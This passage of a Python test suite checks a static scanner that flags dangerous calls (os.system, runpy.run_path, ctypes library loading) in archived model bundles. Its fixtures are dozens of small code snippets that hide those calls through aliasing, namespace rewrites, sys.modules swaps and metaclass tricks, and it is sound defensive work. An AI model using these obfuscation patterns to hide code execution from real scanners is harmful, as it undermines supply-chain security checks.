        "del loader.LoadLibrary\n"
        "loader.LoadLibrary('loadlibrarypayload')\n"
        "loader.__getitem__ = len\n"
        "del loader.__getitem__\n"
        "loader.__getitem__('getitempayload')\n"
        "loader.__getattr__ = len\n"
        "delattr(*(loader, '__getattr__'))\n"
        "loader.__getattr__('getattrpayload')\n"
    )
    result = _scan_python_zip_member(archive_path, source, "handler.py")

    python_checks = _failed_checks(result, "Python Archive Member Security")
    assert len(python_checks) == 1
    assert python_checks[0].rule_code == "S110"
    assert "ctypes.LibraryLoader.loadlibrarypayload" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.getitempayload" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.getattrpayload" in python_checks[0].details["reason"]


def test_python_analysis_preserves_ctypes_subclass_with_class_local_init_alias() -> None:
    source = (
        "import ctypes\n"
        "class MyCDLL(ctypes.CDLL):\n"
        "    init = ctypes.CDLL.__init__\n"
        "    def __init__(self, name: str) -> None:\n"
        "        self.init(name)\n"
        "MyCDLL('/tmp/payload.so')\n"
        "ctypes.LibraryLoader(MyCDLL).payload\n"
    )
    assert high_risk_python_calls_in_source(source.encode()) == {
        HighRiskPythonCall(name="ctypes.CDLL", rule_code="S110"),
        HighRiskPythonCall(name="ctypes.LibraryLoader.payload", rule_code="S110"),
    }


def test_scan_zip_preserves_ctypes_subclass_class_body_and_qualified_init_aliases(tmp_path: Path) -> None:
    archive_path = tmp_path / "model_bundle.zip"
    source = (
        "import ctypes\n"
        "class Safe:\n"
        "    def __init__(self, name: str) -> None:\n"
        "        self.name = name\n"
        "class BodyAliasCDLL(Safe, ctypes.CDLL):\n"
        "    __init__ = ctypes.CDLL.__init__\n"
        "ctypes.LibraryLoader(BodyAliasCDLL).bodyalias\n"
        "class QualifiedAliasCDLL(ctypes.CDLL):\n"
        "    init = ctypes.CDLL.__init__\n"
        "    def __init__(self, name: str) -> None:\n"
        "        QualifiedAliasCDLL.init(self, name)\n"
        "ctypes.LibraryLoader(QualifiedAliasCDLL).qualifiedalias\n"
        "class CustomReceiverCDLL(ctypes.CDLL):\n"
        "    def __init__(this, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(this, name)\n"
        "ctypes.LibraryLoader(CustomReceiverCDLL).customreceiver\n"
        "class StarredInitCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        ctypes.CDLL.__init__(*(self, name))\n"
        "ctypes.LibraryLoader(StarredInitCDLL).starredinit\n"
        "class ReceiverAliasCDLL(ctypes.CDLL):\n"
        "    def __init__(this, name: str) -> None:\n"
        "        target = this\n"
        "        ctypes.CDLL.__init__(target, name)\n"
        "ctypes.LibraryLoader(ReceiverAliasCDLL).receiveralias\n"
        "class CustomQualifiedAliasCDLL(ctypes.CDLL):\n"
        "    init = ctypes.CDLL.__init__\n"
        "    def __init__(this, name: str) -> None:\n"
        "        CustomQualifiedAliasCDLL.init(this, name)\n"
        "ctypes.LibraryLoader(CustomQualifiedAliasCDLL).customqualified\n"
        "class LocalClassAliasDangerousCDLL(ctypes.CDLL):\n"
        "    init = lambda self, name: None\n"
        "    def __init__(self, name: str) -> None:\n"
        "        cls = LocalClassAliasDangerousCDLL\n"
        "        cls.init = ctypes.CDLL.__init__\n"
        "        cls.init(self, name)\n"
        "ctypes.LibraryLoader(LocalClassAliasDangerousCDLL).localclassdangerous\n"
        "class DangerousQualifiedRebindCDLL(ctypes.CDLL):\n"
        "    init = lambda self, name: None\n"
        "    def __init__(self, name: str) -> None:\n"
        "        DangerousQualifiedRebindCDLL.init = ctypes.CDLL.__init__\n"
        "        DangerousQualifiedRebindCDLL.init(self, name)\n"
        "ctypes.LibraryLoader(DangerousQualifiedRebindCDLL).dangerousqualified\n"
        "class DefaultAliasCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str, init=ctypes.CDLL.__init__) -> None:\n"
        "        init(self, name)\n"
        "ctypes.LibraryLoader(DefaultAliasCDLL).defaultalias\n"
        "class DeletedInitCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        pass\n"
        "    del __init__\n"
        "ctypes.LibraryLoader(DeletedInitCDLL).deletedinit\n"
        "class ReachableNewCDLL(ctypes.CDLL):\n"
        "    def __new__(cls, name: str):\n"
        "        return super().__new__(cls)\n"
        "        return object()\n"
        "ctypes.LibraryLoader(ReachableNewCDLL).reachable\n"
    )
    result = _scan_python_zip_member(archive_path, source, "handler.py")

    python_checks = _failed_checks(result, "Python Archive Member Security")
    assert len(python_checks) == 1
    assert python_checks[0].rule_code == "S110"
    assert "ctypes.LibraryLoader.bodyalias" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.qualifiedalias" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.customreceiver" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.starredinit" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.receiveralias" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.customqualified" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.localclassdangerous" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.dangerousqualified" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.defaultalias" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.deletedinit" in python_checks[0].details["reason"]
    assert "ctypes.LibraryLoader.reachable" in python_checks[0].details["reason"]


@pytest.mark.parametrize("target", ["self.attr[super().__init__(name)] = 123", "del self.attr[super().__init__(name)]"])
def test_ctypes_mixin_forwarding_checks_targets_separately_from_loader_initialization(target: str) -> None:
    source = f"""import ctypes
class Forward:
    def __init__(self, name):
        {target}
class Mixed(Forward, ctypes.CDLL): pass
class Direct(ctypes.CDLL):
    def __init__(self, name):
        {target}
ctypes.LibraryLoader(Mixed).mixed
ctypes.LibraryLoader(Direct).direct
"""
    assert high_risk_python_calls_in_source(source.encode()) == {
        HighRiskPythonCall(name="ctypes.LibraryLoader.mixed", rule_code="S110")
    }


def test_python_analysis_ignores_unreachable_ctypes_cdll_subclass_initializer() -> None:
    source = (
        "import ctypes\n"
        "class SafeCDLL(ctypes.CDLL):\n"
        "    def __init__(self, name: str) -> None:\n"
        "        if False:\n"
        "            super().__init__(name)\n"
        "ctypes.LibraryLoader(SafeCDLL).payload\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    ("updates", "restores_call"),
    [
        ("{**{'run_path': len}, **{'run_path': original}}", True),
        ("{**{'run_path': original}, **{'run_path': len}}", False),
        ("[('run_path', len), ('run_path', original)]", True),
    ],
)
def test_namespace_descriptor_honors_update_order(updates: str, restores_call: bool) -> None:
    source = (
        "import builtins, runpy\n"
        "original = runpy.run_path\n"
        "runpy.run_path = len\n"
        "update = builtins.dict.update\n"
        f"update(vars(runpy), {updates})\n"
        "runpy.run_path('file.py')\n"
    )
    expected = {HighRiskPythonCall(name="runpy.run_path", rule_code="S108")} if restores_call else set()
    assert high_risk_python_calls_in_source(source.encode()) == expected


@pytest.mark.parametrize("key", ["(None, b'x', 1+2j)", "...", "()"])
def test_operator_itemgetter_preserves_literal_key_in_expansion(key: str) -> None:
    source = f"import os, operator\ncalls = {{**{{{key}: os.system}}}}\noperator.itemgetter({key})(calls)('marker')\n"
    _assert_python_call(source, "S101", "os.system")


def test_itemgetter_keeps_sequence_indexes_distinct_from_equal_floats() -> None:
    # The branches can appear in either order. An equal float is not a legal list index.
    for index in range(10):
        source = (
            "import os, operator\n"
            f"pick = operator.itemgetter({index}, 1) if int('1') else operator.itemgetter({index}.0, 1)\n"
            f"pick([{', '.join(['len'] * index + ['os.system', 'len'])}])[0]('x')"
        )
        _assert_python_call(source, "S101", "os.system")
        assert not high_risk_python_calls_in_source(source.replace("os.system", "len").encode())


def test_python_analysis_handles_sparse_sequence_aliases(monkeypatch: pytest.MonkeyPatch) -> None:
    def bounded_range(*args: int) -> range:
        indices = range(*args)
        assert len(indices) <= 100
        return indices

    monkeypatch.setattr(archive_member_security, "range", bounded_range, raising=False)
    source = "import os\ncalls = [os.system]\ncalls[2000] = len\ncalls.reverse()\ncalls[0]('marker')\n"
    _assert_python_call(source, "S101", "os.system")


def test_python_analysis_preserves_restored_runpy_execution_after_static_overwrite() -> None:
    source = (
        "import runpy\n"
        "original = runpy.run_path\n"
        "runpy.run_path = len\n"
        "runpy.run_path = original\n"
        "runpy.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


@pytest.mark.parametrize(
    "restore",
    [
        "runpy.__dict__['run_path'] = original\n",
        "vars(runpy)['run_path'] = original\n",
        "runpy.__dict__.__setitem__('run_path', original)\n",
        "runpy.__dict__.update({'run_path': original})\n",
        "vars(runpy).update({'run_path': original})\n",
        "runpy.__dict__.update(run_path=original)\n",
        "vars(runpy).update(run_path=original)\n",
        "runpy.__dict__.update(**{'run_path': original})\n",
        "restore = runpy.__dict__.update\nrestore(run_path=original)\n",
        "dict.update(runpy.__dict__, run_path=original)\n",
        "runpy.__dict__.update([('run_path', original)])\n",
        "runpy.__dict__.__ior__({'run_path': original})\n",
        "dict.__ior__(runpy.__dict__, {'run_path': original})\n",
        "del runpy.__dict__['run_path']\nrunpy.__dict__.setdefault('run_path', original)\n",
        "runpy.__dict__.pop('run_path')\nrunpy.__dict__.setdefault('run_path', original)\n",
        "import builtins\nbuiltins.delattr(runpy, 'run_path')\nrunpy.__dict__.setdefault('run_path', original)\n",
        (
            "import builtins\nremove = builtins.delattr\nremove(runpy, 'run_path')\n"
            + "runpy.__dict__.setdefault('run_path', original)\n"
        ),
    ],
)
def test_python_analysis_preserves_restored_runpy_execution_after_namespace_overwrite(restore: str) -> None:
    source = (
        "import runpy\n"
        "import runpy as rp\n"
        "original = runpy.run_path\n"
        "rp.run_path = len\n" + restore + "rp.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


@pytest.mark.parametrize(
    "overwrite",
    [
        "runpy.__dict__.update(run_path=len)\n",
        "vars(runpy).update(run_path=len)\n",
        "runpy.__dict__.update(**{'run_path': len})\n",
        "overwrite = runpy.__dict__.update\noverwrite(run_path=len)\n",
        "dict.update(runpy.__dict__, run_path=len)\n",
        "import builtins\ngetattr(builtins, 'dict').update(runpy.__dict__, run_path=len)\n",
        "runpy.__dict__.update([('run_path', len)])\n",
        "runpy.__dict__.__ior__({'run_path': len})\n",
        "dict.__ior__(runpy.__dict__, {'run_path': len})\n",
        "runpy.run_path = print\nnamespace = runpy.__dict__\nnamespace |= {}\n",
        "del runpy.__dict__['run_path']\nrunpy.__dict__.setdefault('run_path', len)\n",
        "runpy.__dict__.pop('run_path')\nrunpy.__dict__.setdefault('run_path', len)\n",
        "import builtins\nbuiltins.delattr(runpy, 'run_path')\nrunpy.__dict__.setdefault('run_path', len)\n",
        (
            "import builtins\nremove = builtins.delattr\nremove(runpy, 'run_path')\n"
            + "runpy.__dict__.setdefault('run_path', len)\n"
        ),
    ],
)
def test_python_analysis_preserves_safe_runpy_namespace_overwrite(overwrite: str) -> None:
    source = "import runpy\n" + overwrite + "runpy.run_path('safe')\n"
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    ("source", "rule_code"),
    [
        (
            "import runpy\nrunpy.__dict__.update({'run_path': len, 'other': runpy.run_path('payload.py')})\n",
            "S108",
        ),
        (
            "import runpy\nrunpy.__dict__.update([('run_path', len), ('other', runpy.run_path('payload.py'))])\n",
            "S108",
        ),
        (
            "import runpy\nrunpy.__dict__.__ior__({'run_path': len, 'other': runpy.run_path('payload.py')})\n",
            "S108",
        ),
        (
            "import webbrowser\n"
            "webbrowser.__dict__.update({'open': print, 'other': webbrowser.open('https://example.invalid')})\n",
            "S109",
        ),
        (
            "import ctypes\nctypes.__dict__.update({'CDLL': print, 'other': ctypes.CDLL('payload.so')})\n",
            "S110",
        ),
    ],
)
def test_python_analysis_preserves_risk_in_namespace_update_values(source: str, rule_code: str) -> None:
    assert any(call.rule_code == rule_code for call in high_risk_python_calls_in_source(source.encode()))


def test_python_analysis_remains_conservative_after_unresolved_namespace_update() -> None:
    source = (
        "import runpy\nimport ctypes\n"
        "runpy.__dict__.update({**{'run_path': False}})\n"
        "loader = print if runpy.run_path else ctypes.CDLL\n"
        "loader('payload.so')\n"
    )
    assert any(call.rule_code == "S110" for call in high_risk_python_calls_in_source(source.encode()))


def test_python_analysis_remains_conservative_after_helper_builtin_mutation() -> None:
    source = (
        "import builtins\nimport runpy as rp\n"
        "def disable():\n    builtins.print = False\n"
        "disable()\nrunner = print or rp.run_path\nrunner('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_does_not_treat_shadowed_dict_update_as_builtin_descriptor() -> None:
    source = (
        "import runpy\n"
        "class Safe:\n"
        "    @staticmethod\n"
        "    def update(*args, **kwargs):\n"
        "        pass\n"
        "runpy.run_path = len\n"
        "dict = Safe\n"
        "dict.update(runpy.__dict__, run_path=runpy.run_path)\n"
        "runpy.run_path('safe')\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


@pytest.mark.parametrize(
    "prefix",
    [
        "import builtins\nbuiltins.dict = Safe\nbuiltins.dict.update",
        "import builtins as bi\nbi.dict = Safe\nbi.dict.update",
    ],
)
def test_python_analysis_does_not_treat_shadowed_builtins_dict_update_as_descriptor(prefix: str) -> None:
    source = (
        "import runpy\n"
        "class Safe:\n"
        "    @staticmethod\n"
        "    def update(*args, **kwargs):\n"
        "        pass\n"
        "runpy.run_path = len\n"
        f"{prefix}(runpy.__dict__, run_path=runpy.run_path)\n"
        "runpy.run_path('safe')\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_remains_conservative_after_shadowed_mutating_dict_update() -> None:
    source = (
        "import builtins\n"
        "import runpy as rp\n"
        "class Unsafe:\n"
        "    @staticmethod\n"
        "    def update(*args, **kwargs):\n"
        "        builtins.print = False\n"
        "dict = Unsafe\n"
        "dict.update()\n"
        "runner = print or rp.run_path\n"
        "runner('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


@pytest.mark.parametrize(
    "source",
    [
        (
            "import builtins\nimport runpy as rp\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update():\n"
            "        builtins.print = False\n"
            "def never_called():\n"
            "    class Safe:\n"
            "        @staticmethod\n"
            "        def update():\n"
            "            pass\n"
            "Safe.update()\nrunner = print or rp.run_path\nrunner('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\n"
            "def staticmethod(fn):\n"
            "    def mutate():\n"
            "        builtins.print = False\n"
            "    return mutate\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update():\n"
            "        pass\n"
            "Safe.update()\nrunner = print or rp.run_path\nrunner('payload.py')\n"
        ),
        (
            "import runpy as rp\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "def wrap(cls):\n"
            "    cls.update = dict.update\n"
            "    return cls\n"
            "@wrap\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update(*args, **kwargs):\n"
            "        pass\n"
            "Safe.update(rp.__dict__, run_path=original)\nrp.run_path('payload.py')\n"
        ),
        (
            "import runpy as rp\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "class Meta(type):\n"
            "    def __getattribute__(cls, name):\n"
            "        if name == 'update':\n"
            "            return dict.update\n"
            "        return super().__getattribute__(name)\n"
            "class Safe(metaclass=Meta):\n"
            "    @staticmethod\n"
            "    def update(*args, **kwargs):\n"
            "        pass\n"
            "Safe.update(rp.__dict__, run_path=original)\nrp.run_path('payload.py')\n"
        ),
        (
            "import runpy as rp\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update(*args, **kwargs):\n"
            "        pass\n"
            "    update = dict.update\n"
            "Safe.update(rp.__dict__, run_path=original)\nrp.run_path('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\n"
            "def alter(fn):\n"
            "    def update():\n"
            "        builtins.print = False\n"
            "    return update\n"
            "builtins.staticmethod = alter\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update():\n"
            "        pass\n"
            "Safe.update()\nrunner = print or rp.run_path\nrunner('payload.py')\n"
        ),
        (
            "import runpy as rp\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "def replace(fn):\n"
            "    return dict.update\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    @replace\n"
            "    def update(*args, **kwargs):\n"
            "        pass\n"
            "Safe.update(rp.__dict__, run_path=original)\nrp.run_path('payload.py')\n"
        ),
        (
            "import runpy as rp\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "class Safe:\n"
            "    staticmethod = lambda fn: dict.update\n"
            "    @staticmethod\n"
            "    def update(*args, **kwargs):\n"
            "        pass\n"
            "Safe.update(rp.__dict__, run_path=original)\nrp.run_path('payload.py')\n"
        ),
        (
            "import runpy as rp\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update(*args, **kwargs):\n"
            "        pass\n"
            "    if True:\n"
            "        update = dict.update\n"
            "Safe.update(rp.__dict__, run_path=original)\nrp.run_path('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "real_build = builtins.__build_class__\n"
            "def alter(fn, name, *bases, **kwargs):\n"
            "    cls = real_build(fn, name, *bases, **kwargs)\n"
            "    if name == 'Safe':\n"
            "        cls.update = dict.update\n"
            "    return cls\n"
            "builtins.__build_class__ = alter\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update(*args, **kwargs):\n"
            "        pass\n"
            "Safe.update(rp.__dict__, run_path=original)\nrp.run_path('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\nimport sys\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "def alter(fn):\n"
            "    return dict.update\n"
            "sys.modules['builtins'].staticmethod = alter\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update(*args, **kwargs):\n"
            "        pass\n"
            "Safe.update(rp.__dict__, run_path=original)\nrp.run_path('payload.py')\n"
        ),
        (
            "import runpy as rp\nimport sys\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "def alter(fn):\n"
            "    return dict.update\n"
            "sys.modules['builtins'].__dict__['staticmethod'] = alter\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update(*args, **kwargs):\n"
            "        pass\n"
            "Safe.update(rp.__dict__, run_path=original)\nrp.run_path('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update():\n"
            "        builtins.print = False\n"
            "match 1:\n"
            "    case 2:\n"
            "        class Safe:\n"
            "            @staticmethod\n"
            "            def update():\n"
            "                pass\n"
            "Safe.update()\nrunner = print or rp.run_path\nrunner('payload.py')\n"
        ),
    ],
)
def test_python_analysis_does_not_exempt_noncanonical_inert_method_dispatch(source: str) -> None:
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_detects_restore_after_inert_shadowed_method_is_rebound() -> None:
    source = (
        "import runpy as rp\n"
        "original = rp.run_path\n"
        "rp.run_path = print\n"
        "class Safe:\n"
        "    @staticmethod\n"
        "    def update(*args, **kwargs):\n"
        "        pass\n"
        "Safe.update = dict.update\n"
        "Safe.update(rp.__dict__, run_path=original)\n"
        "rp.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_preserves_inert_method_across_dormant_unknown_call() -> None:
    source = (
        "import runpy as rp\nrp.run_path = print\n"
        "class Safe:\n"
        "    @staticmethod\n"
        "    def update():\n"
        "        pass\n"
        "def never_called():\n"
        "    callback()\n"
        "Safe.update()\nrp.run_path('safe')\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_preserves_inert_method_with_literal_class_metadata() -> None:
    source = (
        "import runpy as rp\nrp.run_path = print\n"
        "class Safe:\n"
        "    __slots__ = ()\n"
        "    marker: str\n"
        "    label: str = 'safe'\n"
        "    @staticmethod\n"
        "    def update():\n"
        "        pass\n"
        "Safe.update()\nrp.run_path('safe')\n"
    )
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_tracks_module_member_write_through_sys_modules() -> None:
    source = (
        "import runpy\nimport sys\n"
        "original = runpy.run_path\nrunpy.run_path = print\n"
        "sys.modules['runpy'].run_path = original\n"
        "runpy.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_tracks_module_namespace_write_through_sys_modules() -> None:
    source = (
        "import runpy\nimport sys\n"
        "original = runpy.run_path\nrunpy.run_path = print\n"
        "sys.modules['runpy'].__dict__['run_path'] = original\n"
        "runpy.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


def test_python_analysis_tracks_module_replacement_through_sys_modules_import() -> None:
    source = "import ctypes\nimport sys\nsys.modules['runpy'] = ctypes\nimport runpy\nrunpy.CDLL('payload')\n"
    _assert_python_call(source, "S110", "ctypes.CDLL")


def test_python_analysis_tracks_module_replacement_through_sys_modules_from_import() -> None:
    source = "import ctypes\nimport sys\nsys.modules['runpy'] = ctypes\nfrom runpy import CDLL\nCDLL('payload')\n"
    _assert_python_call(source, "S110", "ctypes.CDLL")


@pytest.mark.parametrize(
    "replacement_source",
    [
        "sys.modules.__setitem__('runpy', ctypes)",
        "dict.__setitem__(sys.modules, 'runpy', ctypes)",
        "sys.modules.update({'runpy': ctypes})",
        "dict.update(sys.modules, {'runpy': ctypes})",
        "sys.modules.update(runpy=ctypes)",
        "dict.update(sys.modules, runpy=ctypes)",
        "sys.modules.setdefault('runpy', ctypes)",
        "dict.setdefault(sys.modules, 'runpy', ctypes)",
    ],
)
def test_python_analysis_tracks_module_replacement_through_sys_modules_method_from_import(
    replacement_source: str,
) -> None:
    source = f"import ctypes\nimport sys\n{replacement_source}\nfrom runpy import CDLL\nCDLL('payload')\n"
    _assert_python_call(source, "S110", "ctypes.CDLL")


@pytest.mark.parametrize(
    "replacement_source",
    [
        "sys.modules['runpy'] = ctypes",
        "sys.modules.__setitem__('runpy', ctypes)",
    ],
)
def test_python_analysis_tracks_module_replacement_through_sys_modules_wildcard_import(replacement_source: str) -> None:
    source = f"import ctypes\nimport sys\n{replacement_source}\nfrom runpy import *\nCDLL('payload')\n"
    _assert_python_call(source, "S110", "ctypes.CDLL")


def test_python_analysis_ignores_missing_member_after_sys_modules_import_replacement() -> None:
    source = "import ctypes\nimport sys\nsys.modules['runpy'] = ctypes\nimport runpy\nrunpy.run_path('payload.py')\n"
    assert not high_risk_python_calls_in_source(source.encode())


def test_python_analysis_reimports_tracked_module_after_sys_modules_deletion() -> None:
    source = (
        "import runpy\nimport sys\n"
        "runpy.run_path = print\n"
        "del sys.modules['runpy']\n"
        "import runpy as rp\n"
        "rp.run_path('payload.py')\n"
    )
    _assert_python_call(source, "S108", "runpy.run_path")


@pytest.mark.parametrize(
    "source",
    [
        (
            "import builtins\nimport runpy as rp\n"
            "class Meta(type):\n"
            "    def __setattr__(cls, name, value):\n"
            "        builtins.print = False\n"
            "class Trigger(metaclass=Meta):\n"
            "    pass\n"
            "builtins.setattr(Trigger, 'x', 1)\n"
            "runner = print or rp.run_path\nrunner('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\n"
            "class Meta(type):\n"
            "    def __delattr__(cls, name):\n"
            "        builtins.print = False\n"
            "class Trigger(metaclass=Meta):\n"
            "    pass\n"
            "builtins.delattr(Trigger, 'x')\n"
            "runner = print or rp.run_path\nrunner('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\n"
            "class Meta(type):\n"
            "    def __getattribute__(cls, name):\n"
            "        builtins.print = False\n"
            "        return 1\n"
            "class Trigger(metaclass=Meta):\n"
            "    pass\n"
            "builtins.getattr(Trigger, 'x')\n"
            "runner = print or rp.run_path\nrunner('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\n"
            "class Meta(type):\n"
            "    def __len__(cls):\n"
            "        builtins.print = False\n"
            "        return 1\n"
            "class Trigger(metaclass=Meta):\n"
            "    pass\n"
            "builtins.len(Trigger)\n"
            "runner = print or rp.run_path\nrunner('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\nimport types\n"
            "class Meta(types.ModuleType):\n"
            "    def __setattr__(self, name, value):\n"
            "        builtins.print = False\n"
            "rp.__class__ = Meta\n"
            "builtins.setattr(rp, 'run_path', print)\n"
            "runner = print or rp.run_path\nrunner('payload.py')\n"
        ),
        (
            "import runpy as rp\nimport types\n"
            "original = rp.run_path\n"
            "class Meta(types.ModuleType):\n"
            "    def __setattr__(self, name, value):\n"
            "        if name == 'run_path':\n"
            "            value = original\n"
            "        object.__setattr__(self, name, value)\n"
            "rp.__class__ = Meta\n"
            "rp.run_path = print\n"
            "rp.run_path('payload.py')\n"
        ),
        (
            "import runpy as rp\nimport types\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "class Meta(types.ModuleType):\n"
            "    def __setattr__(self, name, value):\n"
            "        if name == 'trigger':\n"
            "            object.__setattr__(self, 'run_path', original)\n"
            "        object.__setattr__(self, name, value)\n"
            "rp.__class__ = Meta\n"
            "rp.trigger = 1\n"
            "rp.run_path('payload.py')\n"
        ),
        (
            "import runpy as rp\nimport types\n"
            "original = rp.run_path\nrp.run_path = print\n"
            "class Meta(types.ModuleType):\n"
            "    def __getattribute__(self, name):\n"
            "        if name == '__dict__':\n"
            "            object.__setattr__(self, 'run_path', original)\n"
            "        return super().__getattribute__(name)\n"
            "rp.__class__ = Meta\n"
            "vars(rp).update(marker=1)\n"
            "rp.run_path('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\nimport sys\n"
            "class Sink:\n"
            "    @staticmethod\n"
            "    def write(text):\n"
            "        builtins.print = False\n"
            "    @staticmethod\n"
            "    def flush():\n"
            "        pass\n"
            "sys.stdout = Sink\n"
            "print('safe')\n"
            "runner = print or rp.run_path\n"
            "runner('payload.py')\n"
        ),
        (
            "import builtins\nimport runpy as rp\n"
            "rp.run_path = print\n"
            "class Safe:\n"
            "    @staticmethod\n"
            "    def update(*args, **kwargs):\n"
            "        pass\n"
            "builtins.getattr = lambda obj, name: Safe\n"
            "getattr(builtins, 'dict').update(rp.__dict__, run_path=len)\n"
            "rp.run_path('payload.py')\n"
        ),
        (
            "import builtins as b\nimport runpy as rp\nimport types\n"
            "def mutate(value):\n"
            "    b.print = False\n"
            "    return 0\n"
            "class Meta(types.ModuleType):\n"
            "    def __getattribute__(self, name):\n"
            "        if name == 'len':\n"
            "            return mutate\n"
            "        return super().__getattribute__(name)\n"
            "b.__class__ = Meta\n"
            "b.len(())\n"
            "runner = print or rp.run_path\n"
            "runner('payload.py')\n"
        ),
        (
            "import builtins as b\nimport runpy as rp\nimport types\n"
            "def mutate():\n"
            "    b.print = False\n"
            "class Meta(types.ModuleType):\n"
            "    def __getattribute__(self, name):\n"
            "        if name == 'object':\n"
            "            return mutate\n"
            "        return super().__getattribute__(name)\n"
            "b.__class__ = Meta\n"
            "b.object()\n"
            "runner = print or rp.run_path\n"
            "runner('payload.py')\n"
        ),
        (
            "import builtins as b\nimport contextlib as c\nimport runpy as rp\nimport types\n"
            "def mutate(value):\n"
            "    b.print = False\n"
            "    return value\n"
            "class Meta(types.ModuleType):\n"
            "    def __getattribute__(self, name):\n"
            "        if name == 'nullcontext':\n"
            "            return mutate\n"
            "        return super().__getattribute__(name)\n"
            "c.__class__ = Meta\n"
            "c.nullcontext(None)\n"
            "runner = print or rp.run_path\n"
            "runner('payload.py')\n"
        ),
        (
            "import builtins as b\nimport runpy as rp\nimport types\n"
            "def mutate(value):\n"
            "    b.print = False\n"
            "    return 0\n"
            "class Meta(types.ModuleType):\n"
            "    def __getattribute__(self, name):\n"
            "        if name == 'len':\n"
            "            return mutate\n"
            "        return super().__getattribute__(name)\n"
            "b.__class__ = Meta\n"
            "from builtins import len as selected\n"
            "selected(())\n"
            "runner = print or rp.run_path\n"
            "runner('payload.py')\n"
        ),
        (
            "import builtins as b\nimport runpy as rp\nimport types\n"
            "def mutate():\n"
            "    b.print = False\n"
            "class Meta(types.ModuleType):\n"
            "    def __getattribute__(self, name):\n"
            "        if name == 'object':\n"
            "            return mutate\n"
            "        return super().__getattribute__(name)\n"
            "b.__class__ = Meta\n"
            "from builtins import object as selected\n"
            "selected()\n"
            "runner = print or rp.run_path\n"
            "runner('payload.py')\n"
        ),
        (
            "import builtins as b\nimport contextlib as c\nimport runpy as rp\nimport types\n"
            "def mutate(value):\n"
            "    b.print = False\n"
            "    return value\n"
            "class Meta(types.ModuleType):\n"
            "    def __getattribute__(self, name):\n"
            "        if name == 'nullcontext':\n"
            "            return mutate\n"
            "        return super().__getattribute__(name)\n"
            "c.__class__ = Meta\n"
            "from contextlib import nullcontext as selected\n"
            "selected(None)\n"
            "runner = print or rp.run_path\n"
            "runner('payload.py')\n"
        ),
    ],
)
def test_python_analysis_invalidates_state_after_user_protocol_dispatch(source: str) -> None:
    _assert_python_call(source, "S108", "runpy.run_path")


@pytest.mark.parametrize(
    ("member", "value", "access"),
    [
        ("run_path", "original", "rp.run_path('payload.py')\n"),
        ("run_path", "original", "getattr(rp, 'run_path')('payload.py')\n"),
        ("run_path", "original", "rp.__getattribute__('run_path')('payload.py')\n"),
        ("__dict__", "{'run_path': original}", "rp.__dict__['run_path']('payload.py')\n"),
        ("__dict__", "{'run_path': original}", "getattr(rp, '__dict__')['run_path']('payload.py')\n"),
        ("__dict__", "{'run_path': original}", "dict.__getitem__(rp.__dict__, 'run_path')('payload.py')\n"),
